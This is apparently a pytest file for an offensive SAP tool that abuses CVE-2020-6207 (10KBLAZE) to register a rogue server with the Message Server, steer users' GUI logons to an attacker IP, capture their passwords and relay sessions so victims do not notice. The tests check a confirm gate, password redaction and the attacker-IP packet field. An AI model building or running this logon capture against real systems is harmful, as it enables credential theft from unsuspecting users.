#!/usr/bin/env python3
"""Tests for the CVE-2020-6207 / 10KBLAZE DIAG logon capture.

Covers the three pieces that let us harvest an interactive logon off the
Message Server's load balancer and relay the victim's session through to a
real app server so they don't notice:

- ``sap_ms_logon_capture``: the listener (basic construction / lifecycle) and
  the ``steer_clients_via_ms`` confirm gate.
- ``sapmap_gui._ms_logon_*`` helpers: start/reuse/stop + the capture summary
  that MUST NOT leak the captured password or other replayable material.
- The raw-IP fix in ``sap_ms_betrusted.betrusted``: the MS_SET_LOGON host
  field is now the attacker IP (not an un-resolvable ``*.sapmap.local``),
  so victim GUIs can actually connect without an /etc/hosts hack.
"""
from __future__ import annotations

import inspect
import json
import socket

import pytest

import sapmap_gui as gui
import sap_ms_logon_capture as lc
import sap_ms_betrusted as betr
from sapmap_models import Credentials


# ---------------------------------------------------------------------------
# listener lifecycle + GUI registry
# ---------------------------------------------------------------------------

def test_ms_logon_start_capture_registers_and_reuses_and_stops():
    sid = "DIAGCAP1"
    lst, started, err = gui._ms_logon_start_capture(sid, 0)
    try:
        assert err == ""
        assert lst is not None and started is True
        # second call with the same port reuses the live listener
        lst2, started2, _ = gui._ms_logon_start_capture(sid, lst.bind_port)
        assert lst2 is lst and started2 is False
        assert gui._ms_logon_listener_get(sid) is lst
    finally:
        popped = gui._ms_logon_listener_pop(sid)
        if popped is not None:
            try: popped.stop()
            except Exception: pass
    assert gui._ms_logon_listener_get(sid) is None


def test_ms_logon_capture_summary_none_is_not_listening():
    s = gui._ms_logon_capture_summary(None)
    assert s["listening"] is False
    assert s["captured_logons"] == 0
    assert s["upstream"] == ""


def test_ms_logon_capture_summary_omits_password_in_relay_mode():
    """A listener that has captured a password-based logon must expose counts
    and username/client only — the password must never appear in the summary
    (it's on Credentials.password and in the loot file, not the UI JSON)."""
    sid = "DIAGCAP2"
    up = ("198.51.100.42", 3200)  # RFC 5737 TEST-NET-2 — docs-only
    lst, _, err = gui._ms_logon_start_capture(sid, 0, upstream=up,
                                              target_sid=sid)
    assert err == "" and lst is not None
    try:
        lst.captured_credentials.append(
            Credentials(username="VICTIM", password="DO-NOT-LEAK-ME",
                        client="001"))
        lst.raw_captures.append(("203.0.113.9:40001", 512, "/loot/x.bin"))
        s = gui._ms_logon_capture_summary(lst)
        blob = json.dumps(s)
        assert s["listening"] is True
        assert s["captured_logons"] == 1
        assert s["raw_captures"] == 1
        assert s["upstream"] == "198.51.100.42:3200"
        # non-secret metadata is surfaced…
        assert any(l["user"] == "VICTIM" for l in s["logons"])
        # …but the password must NOT appear anywhere in the summary JSON
        assert "DO-NOT-LEAK-ME" not in blob
    finally:
        gui._ms_logon_listener_pop(sid)
        try: lst.stop()
        except Exception: pass


# ---------------------------------------------------------------------------
# steer confirm gate
# ---------------------------------------------------------------------------

def test_steer_clients_via_ms_refuses_without_confirm():
    """The MS steer is a mutation; without confirm=True it must no-op and
    return a clear error so an accidental call cannot touch the target."""
    r = lc.steer_clients_via_ms("198.51.100.1", 3901, "198.51.100.42",
                                attacker_port=3200)
    assert r["ok"] is False
    assert r["steered"] is False
    assert "confirm" in r["error"].lower()


# ---------------------------------------------------------------------------
# the raw-IP host fix in betrusted (regression)
# ---------------------------------------------------------------------------

def test_betrusted_advertises_raw_ip_as_set_logon_host():
    """Regression: previous betrusted versions passed ``f"{our_name}.sapmap.local"``
    (or let the MS fall back to reverse-DNS of our source IP) as the
    MS_SET_LOGON host string.  SAP GUIs resolve that field with
    getaddrinfo() when a user picks us from Server Selection, so a
    non-resolvable name — e.g. ``Mac.arnhem.chello.nl`` observed live — makes
    the GUI fail with NiPGetHostByName before any DIAG capture can run.

    Advertising the raw attacker IP in that field is resolver-free end to
    end.  The source has to express that pairing (set the ``logon_fqdn``
    identifier from ``attacker_ip`` rather than a literal domain), and it
    must not reintroduce the broken literals.
    """
    src = inspect.getsource(betr.betrusted)
    assert "logon_fqdn = attacker_ip" in src, (
        "betrusted() must advertise the attacker IP as the SET_LOGON host "
        "field; earlier versions used an unresolvable name which broke GUI "
        "connect-back.")
    # Allow the literal to appear in comments / docstrings (we deliberately
    # mention it there to explain the regression); only reject it as an
    # active code-level f-string assignment to the host field.
    assert 'logon_fqdn = f"{our_name}.sapmap.local"' not in src, (
        "Found the old unresolvable SET_LOGON host assignment "
        "('{our_name}.sapmap.local') in betrusted(); use the raw attacker "
        "IP instead.")


def test_pkt_set_logon_embeds_host_field_verbatim():
    """pkt_set_logon must include the ``host`` string verbatim so the raw IP
    we pass reaches the MS wire packet."""
    pkt = betr.pkt_set_logon(
        fromname="rogue-as", key=b"\x00" * 8,
        attacker_ip="198.51.100.42", port=3200,
        host="198.51.100.42")
    assert b"198.51.100.42" in pkt
